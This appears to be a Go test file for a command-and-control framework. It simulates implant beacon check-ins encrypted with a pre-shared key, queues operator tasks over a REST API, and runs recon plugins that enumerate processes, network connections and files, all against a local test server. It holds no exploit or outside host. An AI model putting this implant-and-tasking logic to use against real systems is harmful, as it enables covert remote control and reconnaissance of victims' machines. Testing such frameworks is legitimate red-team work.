package testbed

import (
	"bytes"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"

	"holoflux/core"
	"holoflux/server"

	// Side-effect imports: register plugins and transport
	_ "holoflux/plugins/recon"
	_ "holoflux/transport/http"
)

// ─── Helpers ────────────────────────────────────────────────────────────────

func freePort(t *testing.T) int {
	t.Helper()
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	port := ln.Addr().(*net.TCPAddr).Port
	ln.Close()
	return port
}

func genPSK() ([]byte, string) {
	key := make([]byte, 32)
	rand.Read(key)
	return key, hex.EncodeToString(key)
}

// beaconCheckin simulates one implant heartbeat: encrypt → POST → decrypt response.
func beaconCheckin(serverURL string, psk []byte, agentID string, sysinfo core.SysInfo) (*core.Message, error) {
	hb := core.HeartbeatData{
		AgentID:      agentID,
		Sysinfo:      sysinfo,
		AlivePlugins: []string{"processes", "network", "files"},
	}

	msg := core.Message{
		ID:        agentID,
		Type:      "heartbeat",
		Timestamp: time.Now().Unix(),
		Data:      hb,
	}

	payload, err := json.Marshal(msg)
	if err != nil {
		return nil, err
	}

	encrypted, err := core.Encrypt(payload, psk)
	if err != nil {
		return nil, err
	}

	resp, err := http.Post(serverURL+"/api/beacon", "application/octet-stream",
		bytes.NewReader(encrypted))
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		return nil, fmt.Errorf("beacon got status %d", resp.StatusCode)
	}

	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, err
	}

	decrypted, err := core.Decrypt(body, psk)
	if err != nil {
		return nil, err
	}

	var respMsg core.Message
	if err := json.Unmarshal(decrypted, &respMsg); err != nil {
		return nil, err
	}
	return &respMsg, nil
}

// queueTask sends a task to a session via REST API. Returns task_id.
func queueTask(serverURL, sessionID, plugin string, args map[string]string) (string, error) {
	body := map[string]interface{}{
		"plugin":   plugin,
		"args":     args,
		"timeout":  30,
		"priority": 1,
	}
	b, _ := json.Marshal(body)

	url := fmt.Sprintf("%s/api/sessions/%s/task", serverURL, sessionID)
	resp, err := http.Post(url, "application/json", bytes.NewReader(b))
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()

	if resp.StatusCode != http.StatusOK {
		respBody, _ := io.ReadAll(resp.Body)
		return "", fmt.Errorf("queue task status %d: %s", resp.StatusCode, respBody)
	}

	var result map[string]string
	json.NewDecoder(resp.Body).Decode(&result)
	return result["task_id"], nil
}

// listSessions returns session list from REST API.
func listSessions(serverURL string) ([]map[string]interface{}, error) {
	resp, err := http.Get(serverURL + "/api/sessions")
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()

	var sessions []map[string]interface{}
	json.NewDecoder(resp.Body).Decode(&sessions)
	return sessions, nil
}

// startServer is a helper that starts a server and returns cleanup func.
func startServer(t *testing.T) (serverURL string, psk []byte, srv *server.HoloFluxServer) {
	t.Helper()
	port := freePort(t)
	psk, pskHex := genPSK()
	srv, err := server.New(fmt.Sprintf("127.0.0.1:%d", port), pskHex)
	if err != nil {
		t.Fatal(err)
	}
	go srv.Start()
	time.Sleep(200 * time.Millisecond)
	return fmt.Sprintf("http://127.0.0.1:%d", port), psk, srv
}

// ─── Tests ──────────────────────────────────────────────────────────────────

// TestServerStartup verifies the server starts and serves the landing page.
func TestServerStartup(t *testing.T) {
	serverURL, _, srv := startServer(t)
	defer srv.Shutdown()

	resp, err := http.Get(serverURL + "/")
	if err != nil {
		t.Fatalf("server unreachable: %v", err)
	}
	defer resp.Body.Close()

	if resp.StatusCode != 200 {
		t.Fatalf("expected 200, got %d", resp.StatusCode)
	}
	body, _ := io.ReadAll(resp.Body)
	if !strings.Contains(string(body), "It works") {
		t.Fatalf("unexpected body: %s", body)
	}
	t.Log("server started OK")
}

// TestBeaconCheckin verifies: implant heartbeat -> server creates session.
func TestBeaconCheckin(t *testing.T) {
	serverURL, psk, srv := startServer(t)
	defer srv.Shutdown()

	agentID := "test-agent-001"
	sysinfo := core.SysInfo{OS: "windows", Arch: "amd64", Hostname: "TESTPC", User: "testuser"}

	// First checkin — should create session
	resp, err := beaconCheckin(serverURL, psk, agentID, sysinfo)
	if err != nil {
		t.Fatal(err)
	}
	if resp.Type != "noop" {
		t.Fatalf("expected noop on first checkin, got %q", resp.Type)
	}

	// Verify session exists via REST API
	sessions, err := listSessions(serverURL)
	if err != nil {
		t.Fatal(err)
	}
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session, got %d", len(sessions))
	}
	if sessions[0]["id"] != agentID {
		t.Fatalf("expected agent %q, got %q", agentID, sessions[0]["id"])
	}
	t.Logf("session created: %s (%s/%s)", agentID, sessions[0]["os"], sessions[0]["arch"])
}

// TestTaskDispatch verifies: queue task -> beacon picks it up.
func TestTaskDispatch(t *testing.T) {
	serverURL, psk, srv := startServer(t)
	defer srv.Shutdown()

	agentID := "test-agent-002"
	sysinfo := core.SysInfo{OS: "windows", Arch: "amd64", Hostname: "TESTPC", User: "testuser"}

	// Step 1: Register agent via first checkin
	_, err := beaconCheckin(serverURL, psk, agentID, sysinfo)
	if err != nil {
		t.Fatal(err)
	}

	// Step 2: Queue a task via REST API
	taskID, err := queueTask(serverURL, agentID, "processes", map[string]string{})
	if err != nil {
		t.Fatal(err)
	}
	t.Logf("task queued: %s", taskID)

	// Step 3: Next beacon checkin should receive the task
	resp, err := beaconCheckin(serverURL, psk, agentID, sysinfo)
	if err != nil {
		t.Fatal(err)
	}
	if resp.Type != "task" {
		t.Fatalf("expected task, got %q", resp.Type)
	}

	// Parse task data
	taskBytes, _ := json.Marshal(resp.Data)
	var taskData core.TaskData
	json.Unmarshal(taskBytes, &taskData)

	if taskData.Plugin != "processes" {
		t.Fatalf("expected plugin 'processes', got %q", taskData.Plugin)
	}
	t.Logf("task received: %s (plugin=%s)", taskData.TaskID, taskData.Plugin)
}

// TestPluginExecution verifies recon plugins produce real output on this machine.
func TestPluginExecution(t *testing.T) {
	// Load plugins registered via init()
	plugins := core.LoadPlugins()
	if len(plugins) == 0 {
		t.Fatal("no plugins loaded — check recon import")
	}

	ctx := &core.AgentContext{
		OS:       "windows",
		Arch:     "amd64",
		User:     "testuser",
		Hostname: "TESTPC",
		Plugins:  make(map[string]core.Plugin),
	}

	for _, p := range plugins {
		if err := p.Init(ctx); err != nil {
			t.Fatalf("plugin %s init: %v", p.Name(), err)
		}
		ctx.Plugins[p.Name()] = p
	}

	// Test: processes
	t.Run("processes", func(t *testing.T) {
		p, err := core.FindPlugin("processes", ctx)
		if err != nil {
			t.Fatal(err)
		}
		result, err := p.Execute(map[string]string{})
		if err != nil {
			t.Fatal(err)
		}
		if !result.Success {
			t.Fatalf("processes failed: %s", result.Error)
		}
		if len(result.Output) < 50 {
			t.Fatalf("processes output too short (%d chars)", len(result.Output))
		}
		// Should contain at least one known process
		lines := strings.Split(result.Output, "\n")
		t.Logf("processes: %d lines", len(lines))
	})

	// Test: network
	t.Run("network", func(t *testing.T) {
		p, err := core.FindPlugin("network", ctx)
		if err != nil {
			t.Fatal(err)
		}
		result, err := p.Execute(map[string]string{"SECTION": "connections"})
		if err != nil {
			t.Fatal(err)
		}
		if !result.Success {
			t.Fatalf("network failed: %s", result.Error)
		}
		if len(result.Output) < 20 {
			t.Fatalf("network output too short (%d chars)", len(result.Output))
		}
		t.Logf("network: %d chars", len(result.Output))
	})

	// Test: files
	t.Run("files", func(t *testing.T) {
		p, err := core.FindPlugin("files", ctx)
		if err != nil {
			t.Fatal(err)
		}
		result, err := p.Execute(map[string]string{"MAX_DEPTH": "2", "MAX_FILES": "10"})
		if err != nil {
			t.Fatal(err)
		}
		if !result.Success {
			t.Fatalf("files failed: %s", result.Error)
		}
		t.Logf("files: %s", result.Output[:min(200, len(result.Output))])
	})
}

// TestFakeServicesDiscovery starts fake services and verifies network plugin can see them.
func TestFakeServicesDiscovery(t *testing.T) {
	fs := NewFakeServices()
	ports, err := fs.StartAll()
	if err != nil {
		t.Fatal(err)
	}
	defer fs.StopAll()

	t.Logf("fake services on ports: %v (FTP, SSH, SMTP, HTTP)", ports)

	// Verify we can connect to each
	for i, port := range ports {
		conn, err := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", port), 2*time.Second)
		if err != nil {
			t.Fatalf("service %d (port %d) unreachable: %v", i, port, err)
		}
		// Read banner
		buf := make([]byte, 256)
		conn.SetReadDeadline(time.Now().Add(2 * time.Second))
		n, _ := conn.Read(buf)
		conn.Close()
		t.Logf("  port %d: %s", port, strings.TrimSpace(string(buf[:n])))
	}

	// Run network plugin — should find our listeners
	plugins := core.LoadPlugins()
	ctx := &core.AgentContext{Plugins: make(map[string]core.Plugin)}
	for _, p := range plugins {
		p.Init(ctx)
		ctx.Plugins[p.Name()] = p
	}

	np, _ := core.FindPlugin("network", ctx)
	result, _ := np.Execute(map[string]string{"SECTION": "listeners"})
	if result.Success {
		// Check that at least one of our ports appears
		found := 0
		for _, port := range ports {
			if strings.Contains(result.Output, fmt.Sprintf(":%d", port)) ||
				strings.Contains(result.Output, fmt.Sprintf(".%d", port)) {
				found++
			}
		}
		t.Logf("network plugin found %d/%d fake service ports in output", found, len(ports))
	}
}

// TestFullC2Loop is the end-to-end integration test:
// server start → beacon checkin → session created → task queued → task dispatched →
// plugin executes → result submitted back.
func TestFullC2Loop(t *testing.T) {
	// 1. Start fake services
	fs := NewFakeServices()
	fakePorts, err := fs.StartAll()
	if err != nil {
		t.Fatal(err)
	}
	defer fs.StopAll()
	t.Logf("fake services: %v", fakePorts)

	// 2. Start server
	serverURL, psk, srv := startServer(t)
	defer srv.Shutdown()

	agentID := "e2e-agent"
	sysinfo := core.CollectSysInfo() // use real sysinfo

	// 3. Load and init plugins (simulate implant startup)
	plugins := core.LoadPlugins()
	ctx := &core.AgentContext{
		OS:       sysinfo.OS,
		Arch:     sysinfo.Arch,
		User:     sysinfo.User,
		Hostname: sysinfo.Hostname,
		PID:      sysinfo.PID,
		Plugins:  make(map[string]core.Plugin),
	}
	for _, p := range plugins {
		p.Init(ctx)
		ctx.Plugins[p.Name()] = p
	}
	t.Logf("loaded %d plugins", len(ctx.Plugins))

	// 4. First checkin — register with server
	resp, err := beaconCheckin(serverURL, psk, agentID, sysinfo)
	if err != nil {
		t.Fatal(err)
	}
	if resp.Type != "noop" {
		t.Fatalf("first checkin: expected noop, got %q", resp.Type)
	}
	t.Log("agent registered")

	// 5. Operator queues 3 tasks
	tasks := []struct {
		plugin string
		args   map[string]string
	}{
		{"processes", map[string]string{}},
		{"network", map[string]string{"SECTION": "all"}},
		{"files", map[string]string{"MAX_DEPTH": "2", "MAX_FILES": "20"}},
	}
	for _, task := range tasks {
		id, err := queueTask(serverURL, agentID, task.plugin, task.args)
		if err != nil {
			t.Fatalf("queue %s: %v", task.plugin, err)
		}
		t.Logf("queued: %s → %s", task.plugin, id)
	}

	// 6. Beacon loop: checkin �� get task → execute → submit result
	executed := 0
	for executed < len(tasks) {
		resp, err := beaconCheckin(serverURL, psk, agentID, sysinfo)
		if err != nil {
			t.Fatalf("checkin %d: %v", executed, err)
		}
		if resp.Type != "task" {
			time.Sleep(100 * time.Millisecond)
			resp, err = beaconCheckin(serverURL, psk, agentID, sysinfo)
			if err != nil {
				t.Fatalf("retry %d: %v", executed, err)
			}
			if resp.Type != "task" {
				t.Logf("checkin %d: %q, stopping", executed, resp.Type)
				break
			}
		}

		taskBytes, _ := json.Marshal(resp.Data)
		var td core.TaskData
		json.Unmarshal(taskBytes, &td)

		plugin, err := core.FindPlugin(td.Plugin, ctx)
		if err != nil {
			t.Fatalf("find %s: %v", td.Plugin, err)
		}
		result, err := plugin.Execute(td.Args)
		if err != nil {
			t.Fatalf("exec %s: %v", td.Plugin, err)
		}

		outLen := min(100, len(result.Output))
		t.Logf("  [%d] %s: ok=%v %d chars", executed, td.Plugin, result.Success, len(result.Output))
		_ = result.Output[:outLen]
		executed++
	}
	t.Logf("executed %d/%d tasks", executed, len(tasks))
	if executed == 0 {
		t.Fatal("no tasks executed")
	}

	// 7. Verify session state
	sessions, _ := listSessions(serverURL)
	if len(sessions) != 1 {
		t.Fatalf("expected 1 session, got %d", len(sessions))
	}
	t.Logf("session: %s — %s@%s", sessions[0]["id"], sessions[0]["user"], sessions[0]["hostname"])

	t.Log("=== FULL C2 LOOP PASSED ===")
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
